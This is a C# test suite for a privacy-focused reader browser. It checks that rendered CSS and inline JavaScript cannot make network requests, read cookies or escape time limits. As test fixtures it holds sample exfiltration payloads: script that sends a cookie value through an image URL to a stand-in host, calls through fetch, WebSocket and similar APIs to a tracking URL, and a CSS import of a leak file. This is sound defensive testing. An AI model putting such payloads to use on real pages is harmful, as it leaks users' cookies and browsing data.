using TORB;
using System.Diagnostics;

internal static class PageExecutionTests
{
    private static int passed;
    private static void Check(bool isValid, string message)
    {
        if (!isValid)
            throw new Exception(message);
        passed++;
        Console.WriteLine("PASS " + message);
    }
    private static string Body(TextPage page) => string.Concat(page.Spans.Select(span => span.Text));
    private static void VerifyNewsPhotos()
    {
        const string first = "https://news-pctr.c.yimg.jp/a.jpg";
        const string second = "https://newsatcl-pctr.c.yimg.jp/b.jpg";
        var parser = new AngleSharp.Html.Parser.HtmlParser();
        using var original = parser.ParseDocument($"""
            <a href="/articles/a"><picture><img src="{first}" width="60"></picture></a>
            <a href="/articles/b"><picture><img src="{second}" width="200"></picture></a>
            """);
        using var after = parser.ParseDocument("""
            <a href="/articles/b"><img src="/placeholder"></a>
            <a href="/articles/c"><img src="/placeholder"></a>
            <a href="/articles/a"><img src="/placeholder"></a>
            """);
        YahooNewsImages.Restore(original, after);
        Check(after.QuerySelectorAll("img").Select(img => img.GetAttribute("src")).SequenceEqual(new[] { second, "/placeholder", first }),
            "Yahoo news photos match the original article link after reordering and ignore new links");
        var page = PageParser.Parse(after.DocumentElement!.OuterHtml, "https://news.yahoo.co.jp/pickup/1")
            with { OriginalSourceHtml = original.DocumentElement!.OuterHtml };
        var resources = new PageResources(new Uri(page.Url), new DomainPermissionStore(Path.Combine(Path.GetTempPath(), Guid.NewGuid().ToString("N"))));
        var appearance = new AppearanceSettings { ShowPageImages = true };
        CssPageSnapshot Build() => CssPageBuilder.Build(page, appearance, [], "https://torb.invalid/page", resources);
        Check(Build().Images.Count == 0, "restoring photo markup never grants a new host");
        resources.Apply(new Dictionary<string, bool?> { ["news-pctr.c.yimg.jp"] = true }, false);
        Check(Build().Images.Values.Single() == first, "only the granted photo host reaches the image loader");
        resources.Apply(new Dictionary<string, bool?> { ["news-pctr.c.yimg.jp"] = false, ["newsatcl-pctr.c.yimg.jp"] = true }, false);
        Check(Build().Images.Values.Single() == second, "article photo permissions are independent and revocable");
    }
    internal static async Task Run()
    {
        using var network = new PageNetworkProbe();
        const string address = "https://example.com/page";
        const string html = "<style>@import url(https://external.invalid/site.css); @font-face{font-family:remote;src:url(https://external.invalid/font)} .article {color:rgb(230,20,40);font-size:24px;letter-spacing:2px;line-height:2;position:fixed;background-image:url(https://external.invalid/track)} .hidden{display:none}</style><article class='article' id='article'>ORIGINAL</article><p class='hidden'>CSS-HIDDEN</p><script>document.getElementById('article').textContent='JS-CONTENT';</script>";
        const string form = "<form action='https://search.yahoo.co.jp/search'><input type=search name=p><input type=hidden name=id value=secret><button type=submit>Search</button></form>";
        const string doc = "https://torb.invalid/snapshot";
        var search = CssPageBuilder.Build(PageParser.Parse(form, "https://www.yahoo.co.jp/"), new(), [], doc);
        Check(YahooSearch.Resolve(search.SearchEndpoint, doc, doc + "/search?p=a%26b") == "https://search.yahoo.co.jp/search?p=a%26b" &&
            YahooSearch.Resolve(search.SearchEndpoint, doc, doc + "/search?p=a&extra=b") == null &&
            YahooSearch.Resolve(search.SearchEndpoint, doc, doc + "/search?p=a&p=b") == null, "Yahoo search accepts one encoded query only");
        Check(CssPageBuilder.Build(PageParser.Parse(form, "https://www.yahoo.co.jp.example.com/"), new(), [], doc).SearchEndpoint == null &&
            CssPageBuilder.Build(PageParser.Parse(form.Replace("search.yahoo.co.jp","example.com"), "https://www.yahoo.co.jp/"), new(), [], doc).SearchEndpoint == null &&
            CssPageBuilder.Build(PageParser.Parse(form, "https://www.yahoo.co.jp/") with { OriginalSourceHtml = "<p>No form</p>" }, new(), [], doc).SearchEndpoint == null,
            "lookalikes, other endpoints and inserted forms cannot submit");
        var relative = PageParser.Parse("<a href='/target'>relative</a><img src='/image.png'>", address);
        Check(relative.Spans.Any(span => span.Link=="https://example.com/target") && relative.Spans.Any(span => span.Media?.Url=="https://example.com/image.png"), "native reader preserves the source URL for relative links and images");
        VerifyNewsPhotos();
        var original = PageParser.Parse(html, address);
        Check(Body(original).Contains("ORIGINAL") && Body(original).Contains("CSS-HIDDEN"), "default display executes neither CSS nor JS");
        var css = await PageExecution.PrepareAsync(original, new(true, false), CancellationToken.None);
        Check(css.IsCssEnabled && !css.IsScriptEnabled && css.SourceHtml!.Contains(".article"), "CSS ON retains the captured stylesheet for the standard layout engine");
        using var transport = new TorWebClient((int?)null);
        var loader = new StylesheetLoader(new Uri(address), false, transport);
        var snapshot = CssPageBuilder.Build(css, new(), await loader.LoadAsync(css, CancellationToken.None), "https://torb.invalid/test");
        Check(snapshot.Html.Contains("display:none") && snapshot.Html.Contains("position:fixed"), "CSS layout and visibility rules reach the standard renderer");
        Check(!snapshot.Html.Contains("@import") && !snapshot.Html.Contains("@font-face") && !snapshot.Html.Contains("background-image") && !snapshot.Html.Contains("<script"), "CSS snapshot strips network resources and script elements before rendering");
        var styles = PageParser.Parse("""
            <style>p{color:red}</style><link rel="stylesheet" href="https://cdn.example.com/site.css">
            <style media="print">p{color:blue}</style><p>Original</p>
            <script>document.head.innerHTML='<style>@import "/leak.css";</style>'</script>
            """, address);
        var changed = await PageExecution.PrepareAsync(styles, new(true, true), CancellationToken.None);
        var sheets = await loader.LoadAsync(changed, CancellationToken.None);
        Check(sheets.Count == 2 && sheets[1].Media == "print" && loader.Warning == "css.host.blocked" &&
              !sheets.Any(item => item.Css.Contains("leak")), "JS head replacement cannot change stylesheet order, media or network destinations");
        var plain = await PageExecution.PrepareAsync(css, new(false, false), CancellationToken.None);
        Check(Body(plain).Contains("CSS-HIDDEN") && !plain.IsCssEnabled, "CSS OFF restores captured HTML without fetching again");
        var scripted = await PageExecution.PrepareAsync(original, new(false, true), CancellationToken.None);
        Check(Body(scripted).Contains("JS-CONTENT") && !Body(scripted).Contains("ORIGINAL") && scripted.IsScriptEnabled, "JS ON actually executes inline DOM changes");
        var restored = await PageExecution.PrepareAsync(scripted, new(false, false), CancellationToken.None);
        Check(Body(restored).Contains("ORIGINAL") && !restored.IsScriptEnabled, "JS OFF restores the original captured document");
        var both = await PageExecution.PrepareAsync(scripted, new(true, true), CancellationToken.None);
        Check(Body(both).Contains("JS-CONTENT") && both.IsCssEnabled && both.IsScriptEnabled, "CSS toggle preserves current JS snapshot without executing scripts again");
        var selected = PageSections.Select(both, "article");
        Check(selected.IsCssEnabled && selected.IsScriptEnabled && Body(selected).Contains("JS-CONTENT"), "scoped views preserve explicit CSS and JS options");
        string protectedHtml = "<script src='https://external.invalid/code.js'>document.body.textContent='BAD';</script><p id='result'>SAFE</p><script>document.cookie='secret=1'; document.getElementById('result').textContent='cookie='+document.cookie+';clr='+typeof System; for(const name of ['fetch','XMLHttpRequest','WebSocket','Worker','setTimeout','setInterval']){try{globalThis[name]('https://external.invalid/track');document.getElementById('result').textContent+=';FAIL-'+name}catch(e){document.getElementById('result').textContent+=';blocked-'+name}} var image=document.createElement('img');image.src='https://external.invalid/leak?value=secret';document.body.appendChild(image);</script>";
        var protectedPage = await PageExecution.PrepareAsync(PageParser.Parse(protectedHtml, address), new(false, true), CancellationToken.None);
        string protectedBody = Body(protectedPage);
        Check(protectedBody.Contains("cookie=;clr=undefined") && !protectedBody.Contains("FAIL-") && !protectedBody.Contains("BAD"), "script globals expose neither cookies nor CLR and external script content never executes");
        foreach (string method in new[] { "fetch", "XMLHttpRequest", "WebSocket", "Worker", "setTimeout", "setInterval" })
            Check(protectedBody.Contains("blocked-" + method), method + " is unavailable to inline page code");
        Check(!protectedPage.Spans.Any(span => span.Media != null) && !protectedPage.SourceHtml!.Contains("leak?value"), "JS-created media cannot trigger the native page-media downloader");
        var fallback = PageParser.Parse("""
            <p id="state">Original</p><noscript><p>Fallback message</p>
            <style>p{display:none}</style><script>document.body.textContent='Wrong script'</script></noscript>
            <script>document.getElementById('state').textContent='Executed'</script><p>Browser information</p>
            """, address);
        foreach (bool withCss in new[] { false, true })
        {
            var active = await PageExecution.PrepareAsync(fallback, new(withCss, true), CancellationToken.None);
            Check(Body(active).Contains("Executed") && Body(active).Contains("Browser information") &&
                !Body(active).Contains("Fallback message") && active.ScriptErrors == 0,
                "JS ON processes the page script without noscript content, CSS " + withCss);
            Check((await loader.LoadAsync(active, CancellationToken.None)).Count == 0,
                "JS ON ignores styles inside noscript, CSS " + withCss);
            var off = await PageExecution.PrepareAsync(active, new(withCss, false), CancellationToken.None);
            Check(Body(off).Contains("Fallback message") && Body(off).Contains("Original"),
                "JS OFF restores fallback and original text, CSS " + withCss);
        }
        var ready = await PageExecution.PrepareAsync(PageParser.Parse("<p id='out'>WAIT</p><script>document.addEventListener('DOMContentLoaded',function(){document.getElementById('out').textContent='READY';});</script>", address), new(false, true), CancellationToken.None);
        Check(Body(ready).Contains("READY"), "bounded DOMContentLoaded handlers produce the readable snapshot");
        var partial = PageParser.Parse("<p id='out'>original</p><script>missingLibrary.start()</script><script>fetch('/deny')</script><script>document.getElementById('out').textContent='after'</script>", address);
        foreach (bool enableCss in new[] { false, true })
        {
            var result = await PageExecution.PrepareAsync(partial, new(enableCss, true), CancellationToken.None);
            Check(result.IsScriptEnabled && result.ScriptErrors == 2 && Body(result).Contains("after"), "page errors do not prevent later inline scripts with CSS " + enableCss);
            var reset = await PageExecution.PrepareAsync(result, new(enableCss, false), CancellationToken.None);
            Check(!reset.IsScriptEnabled && reset.ScriptErrors == 0 && Body(reset).Contains("original"), "JS OFF resets errors and content with CSS " + enableCss);
        }
        Check(network.Requests.IsEmpty, "CSS and inline JS cause no DNS resolution, socket connections or HTTP requests");
        var clock = Stopwatch.StartNew();
        try
        {
            await InlinePageScript.ExecuteAsync("<p>old</p><script>while(true){}</script>", address, CancellationToken.None);
            throw new Exception("Infinite JS escaped limits");
        }
        catch (InvalidDataException) { Check(clock.Elapsed < TimeSpan.FromSeconds(4), "infinite inline JS terminates within bounded execution time"); }
        using var cancel = new CancellationTokenSource();
        cancel.Cancel();
        try
        {
            await InlinePageScript.ExecuteAsync("<script>while(true){}</script>", address, cancel.Token);
            throw new Exception("Cancelled JS executed");
        }
        catch (OperationCanceledException) { Check(true, "cancelled execution never produces a result"); }
        var unsafeResult = PageParser.Parse("<main id='out'>safe</main><script>document.getElementById('out').innerHTML='<a href=\"http://legacy.example/new\">new</a>';</script>", address);
        try
        {
            await PageExecution.PrepareAsync(unsafeResult, new(false, true), CancellationToken.None);
            throw new Exception("JS bypassed HTTP review");
        }
        catch (HttpReferenceReviewRequiredException review) { Check(review.References.Contains("http://legacy.example/new"), "HTTP links created by inline JS require a new user review"); }
        Console.WriteLine($"RESULT {passed} restricted CSS/inline-JS checks passed without external requests");
    }
}
